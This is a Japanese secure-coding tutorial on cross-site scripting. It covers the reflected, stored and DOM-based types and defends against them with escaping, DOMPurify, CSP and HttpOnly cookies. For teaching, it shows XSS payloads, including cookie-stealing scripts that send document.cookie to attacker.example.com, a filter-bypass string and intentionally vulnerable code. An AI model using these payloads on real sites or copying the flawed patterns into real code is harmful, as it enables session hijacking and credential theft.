# クロスサイトスクリプティング（XSS）の原因と対策

## XSSとは

- クロスサイトスクリプティング（XSS: Cross-Site Scripting）は、Webアプリケーションの脆弱性を利用して悪意のあるスクリプトを注入する攻撃
- ユーザーの入力値が適切に処理されずにHTMLに出力されると、攻撃者のスクリプトがブラウザ上で実行される
- OWASP Top 10に常にランクインするWebアプリケーションの代表的な脆弱性
- CSSとの混同を避けるため「XSS」と略す

> 参照: [OWASP — Cross Site Scripting (XSS)](https://owasp.org/www-community/attacks/xss/)

---

## XSSで何ができてしまうのか

| 被害 | 内容 |
|------|------|
| Cookie窃取 | `document.cookie`でセッションIDを盗み、なりすましログイン |
| キー入力の盗聴 | `addEventListener('keydown', ...)`でパスワード等の入力を記録 |
| ページ改ざん | DOMを操作して偽のログインフォームを表示し、認証情報を窃取 |
| リダイレクト | フィッシングサイトに転送 |
| マルウェア配布 | 悪意のある外部スクリプトを読み込ませる |

```js
// Cookie窃取の例（攻撃者が注入するスクリプト）
<script>
  new Image().src = 'https://attacker.example.com/steal?cookie=' + document.cookie;
</script>
```

---

## XSSの3つの種類

### 反射型XSS（Reflected XSS）

- ユーザーの入力がサーバーのレスポンスにそのまま反映される
- URLのクエリパラメータや検索フォームの入力値が典型的な攻撃ベクター
- 攻撃者が細工したURLをユーザーにクリックさせることで発動

```
攻撃の流れ:

1. 攻撃者が細工したURLを作成
   https://example.com/search?q=<script>alert('XSS')</script>

2. ユーザーがURLをクリック

3. サーバーが検索結果ページにユーザー入力をそのまま埋め込む
   <p>「<script>alert('XSS')</script>」の検索結果</p>

4. ブラウザがスクリプトを実行
```

```js
// 悪い例：クエリパラメータをそのままHTMLに埋め込む
app.get('/search', (req, res) => {
  const query = req.query.q;
  res.send(`<p>「${query}」の検索結果</p>`);  // XSS脆弱性
});

// 良い例：HTMLエスケープしてから埋め込む
import escape from 'escape-html';

app.get('/search', (req, res) => {
  const query = escape(req.query.q);
  res.send(`<p>「${query}」の検索結果</p>`);
});
```

### 格納型XSS（Stored XSS）

- 攻撃者のスクリプトがサーバーのデータベースに保存される
- 保存されたデータを表示するすべてのユーザーに影響する（反射型より被害が大きい）
- 掲示板、コメント欄、プロフィール情報などが攻撃対象

```
攻撃の流れ:

1. 攻撃者がコメント欄にスクリプトを投稿
   「素晴らしい記事ですね！<script>document.location='https://attacker.example.com/steal?c='+document.cookie</script>」

2. サーバーがコメントをデータベースに保存

3. 他のユーザーがページを閲覧するたびにスクリプトが実行される

4. 閲覧したすべてのユーザーのCookieが窃取される
```

```js
// 悪い例：ユーザーの投稿をそのままHTMLに出力
app.get('/comments', async (req, res) => {
  const comments = await db.getComments();
  const html = comments.map(c => `<div class="comment">${c.body}</div>`).join('');
  res.send(html);
});

// 良い例：出力時にHTMLエスケープ
import escape from 'escape-html';

app.get('/comments', async (req, res) => {
  const comments = await db.getComments();
  const html = comments.map(c => `<div class="comment">${escape(c.body)}</div>`).join('');
  res.send(html);
});
```

### DOM-based XSS

- サーバーを経由せず、クライアントサイドのJavaScriptだけで発生するXSS
- JavaScriptがURLのフラグメント（#以降）やlocation、document.referrerなどから値を取得し、DOMに挿入する際に発生
- サーバーのログに痕跡が残りにくく、検出が困難

```js
// 悪い例：URLハッシュの値をinnerHTMLに設定
const name = location.hash.substring(1);
document.getElementById('greeting').innerHTML = `こんにちは、${name}さん`;

// 攻撃URL: https://example.com/page#<img src=x onerror=alert('XSS')>
// → innerHTMLにより<img>タグが解釈され、onerrorが実行される

// 良い例：textContentを使用（HTMLとして解釈されない）
const name = location.hash.substring(1);
document.getElementById('greeting').textContent = `こんにちは、${name}さん`;
```

```js
// 悪い例：document.writeにユーザー入力を渡す
document.write('<p>' + new URLSearchParams(location.search).get('name') + '</p>');

// 良い例：DOM APIで安全にテキストを挿入
const p = document.createElement('p');
p.textContent = new URLSearchParams(location.search).get('name');
document.body.appendChild(p);
```

### 3つの種類の比較

| 種類 | スクリプトの保存場所 | 影響範囲 | 典型的な攻撃対象 |
|------|-------------------|---------|----------------|
| 反射型 | URLパラメータ | リンクをクリックした人 | 検索フォーム、エラーメッセージ |
| 格納型 | データベース | ページを閲覧した全員 | コメント欄、掲示板、プロフィール |
| DOM-based | クライアントのDOM操作 | リンクをクリックした人 | SPA、クライアントサイドルーティング |

> 参照: [OWASP — Types of XSS](https://owasp.org/www-community/Types_of_Cross-Site_Scripting)

---

## XSSの対策

### 1. 出力時のエスケープ（最も重要）

- ユーザー入力をHTMLに出力する際、HTMLの特殊文字をエスケープする
- 入力時ではなく**出力時**にエスケープすることが原則（コンテキストに応じたエスケープが必要なため）

| 文字 | エスケープ後 |
|------|------------|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `&` | `&amp;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |

```js
// 手動でエスケープする場合
function escapeHtml(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}

// ライブラリを使う場合（推奨）
import escape from 'escape-html';
const safe = escape(userInput);
```

### 2. コンテキストに応じたエスケープ

- HTMLの中でも、挿入位置によって必要なエスケープ方法が異なる

```html
<!-- HTMLの本文 → HTMLエスケープ -->
<p>ユーザー名: {{HTMLエスケープされた値}}</p>

<!-- HTML属性値 → 属性値エスケープ（引用符で囲む） -->
<input value="{{HTMLエスケープされた値}}">

<!-- JavaScript内 → JSONエスケープ -->
<script>
  const data = {{JSON.stringifyされた値}};
</script>

<!-- URL内 → URLエンコード -->
<a href="https://example.com/search?q={{encodeURIComponentされた値}}">検索</a>

<!-- CSS内 → CSSエスケープ -->
<style>
  .user-theme { color: {{CSSエスケープされた値}}; }
</style>
```

```html
<!-- 悪い例：属性値を引用符で囲まない -->
<input value={{userInput}}>
<!-- 攻撃: userInput = "x onfocus=alert('XSS') autofocus" -->

<!-- 良い例：属性値を引用符で囲む + エスケープ -->
<input value="{{escape(userInput)}}">
```

### 3. テンプレートエンジン・フレームワークの自動エスケープ

- React、Vue、Angularなどのフレームワークはデフォルトで出力をエスケープする
- テンプレートエンジン（EJS、Pug、Handlebarsなど）も自動エスケープ機能がある

```jsx
// React: JSXはデフォルトでエスケープする（安全）
function Comment({ body }) {
  return <p>{body}</p>;  // HTMLとして解釈されない
}

// React: dangerouslySetInnerHTMLは名前の通り危険
function Comment({ body }) {
  return <p dangerouslySetInnerHTML={{ __html: body }} />;  // XSS脆弱性
}
```

```js
// EJS: <%= %> はエスケープする（安全）
<p><%= userInput %></p>

// EJS: <%- %> はエスケープしない（危険）
<p><%- userInput %></p>
```

```js
// Vue: {{ }} はエスケープする（安全）
<p>{{ userInput }}</p>

// Vue: v-html はエスケープしない（危険）
<p v-html="userInput"></p>
```

- `dangerouslySetInnerHTML`、`v-html`、`<%- %>`などのエスケープ無効化機能はXSSの温床
- 使用する場合は、信頼できるデータのみを渡す or サニタイズライブラリを通す

### 4. サニタイズライブラリの使用

- リッチテキスト（HTML）の入力を許可する必要がある場合、サニタイズライブラリで危険なタグ・属性を除去する

```js
// DOMPurifyを使用したサニタイズ
import DOMPurify from 'dompurify';

// 危険なタグ・属性を除去し、安全なHTMLだけを残す
const dirty = '<p>テキスト</p><script>alert("XSS")</script><img src=x onerror=alert("XSS")>';
const clean = DOMPurify.sanitize(dirty);
// 結果: '<p>テキスト</p><img src="x">'
// → <script>タグとonerror属性が除去される
```

```js
// 悪い例：独自の正規表現でサニタイズを試みる（回避される可能性が高い）
function sanitize(input) {
  return input.replace(/<script>/gi, '').replace(/<\/script>/gi, '');
}
// 回避例: <scr<script>ipt>alert('XSS')</scr</script>ipt>

// 良い例：実績のあるライブラリを使用
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(input);
```

### 5. Content-Security-Policy（CSP）

- CSPはXSS攻撃の被害を軽減する強力な防御層
- スクリプトの実行元を制限することで、注入されたスクリプトの実行を阻止する

```
# インラインスクリプトの実行を禁止する基本設定
Content-Security-Policy: script-src 'self';

# nonceベースのCSP（推奨）
Content-Security-Policy: script-src 'nonce-abc123';
```

- CSPは「多層防御」の1つ。エスケープ処理の代わりにはならない
- エスケープ + CSPの組み合わせが最も効果的

### 6. HttpOnly属性のCookie

- `HttpOnly`属性を付けたCookieはJavaScriptからアクセスできない
- XSSが発生してもセッションIDの窃取を防止できる

```
# 悪い例：HttpOnlyなし → document.cookieで読み取れる
Set-Cookie: session_id=abc123; Path=/;

# 良い例：HttpOnly + Secure + SameSite
Set-Cookie: session_id=abc123; Path=/; HttpOnly; Secure; SameSite=Lax;
```

| 属性 | 効果 |
|------|------|
| `HttpOnly` | JavaScriptからのアクセスを禁止 |
| `Secure` | HTTPS接続でのみCookieを送信 |
| `SameSite=Lax` | クロスサイトのGETリクエスト以外でCookieを送信しない |

> 参照: [MDN — Set-Cookie](https://developer.mozilla.org/ja/docs/Web/HTTP/Headers/Set-Cookie)

---

## フレームワーク別の注意点

### React

```jsx
// 安全: JSXはデフォルトでエスケープ
<p>{userInput}</p>

// 危険: dangerouslySetInnerHTMLを使う場合はサニタイズ必須
import DOMPurify from 'dompurify';
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(htmlContent) }} />

// 危険: hrefにユーザー入力を使う場合（javascript:スキーム）
// 悪い例
<a href={userInput}>リンク</a>
// 攻撃: userInput = "javascript:alert('XSS')"

// 良い例: プロトコルを検証
function safeHref(url) {
  try {
    const parsed = new URL(url);
    if (['http:', 'https:'].includes(parsed.protocol)) return url;
    return '#';
  } catch {
    return '#';
  }
}
<a href={safeHref(userInput)}>リンク</a>
```

### Next.js

```jsx
// Server Componentでも同様にエスケープは自動
// ただしAPIルートでHTMLを返す場合は注意

// 悪い例: APIルートでHTMLを直接構築
export async function GET(request) {
  const name = request.nextUrl.searchParams.get('name');
  return new Response(`<h1>Hello ${name}</h1>`, {
    headers: { 'Content-Type': 'text/html' },
  });
}

// 良い例: APIはJSONで返す（HTMLを返す必要がある場合はエスケープ）
export async function GET(request) {
  const name = request.nextUrl.searchParams.get('name');
  return Response.json({ greeting: `Hello ${name}` });
}
```

---

## XSS対策チェックリスト

| チェック項目 | 対策内容 |
|------------|---------|
| 出力時エスケープ | ユーザー入力をHTMLに出力する際にエスケープ |
| フレームワークの自動エスケープ | React/Vue/Angularのデフォルトエスケープを利用 |
| エスケープ無効化の最小化 | `dangerouslySetInnerHTML`/`v-html`の使用箇所を最小限に |
| サニタイズライブラリ | リッチテキストを許可する場合はDOMPurifyを使用 |
| CSP設定 | `script-src 'self'`を基本にCSPを設定 |
| Cookie保護 | `HttpOnly; Secure; SameSite=Lax`を設定 |
| URL検証 | `href`にユーザー入力を使う場合はプロトコルを検証 |
| innerHTML禁止 | `textContent`または`createElement`を使用 |

---

## まとめ

- XSSはユーザー入力が適切にエスケープされずにHTMLに出力されると発生する
- 反射型・格納型・DOM-basedの3種類があり、格納型が最も影響範囲が広い
- 最も重要な対策は「出力時のエスケープ」。入力時ではなく出力時に行う
- React/Vue等のフレームワークはデフォルトでエスケープするが、エスケープ無効化機能に注意
- 独自のサニタイズ正規表現ではなく、DOMPurifyなどの実績あるライブラリを使用する
- CSP・HttpOnly Cookieなどの多層防御と組み合わせることで被害を最小化する
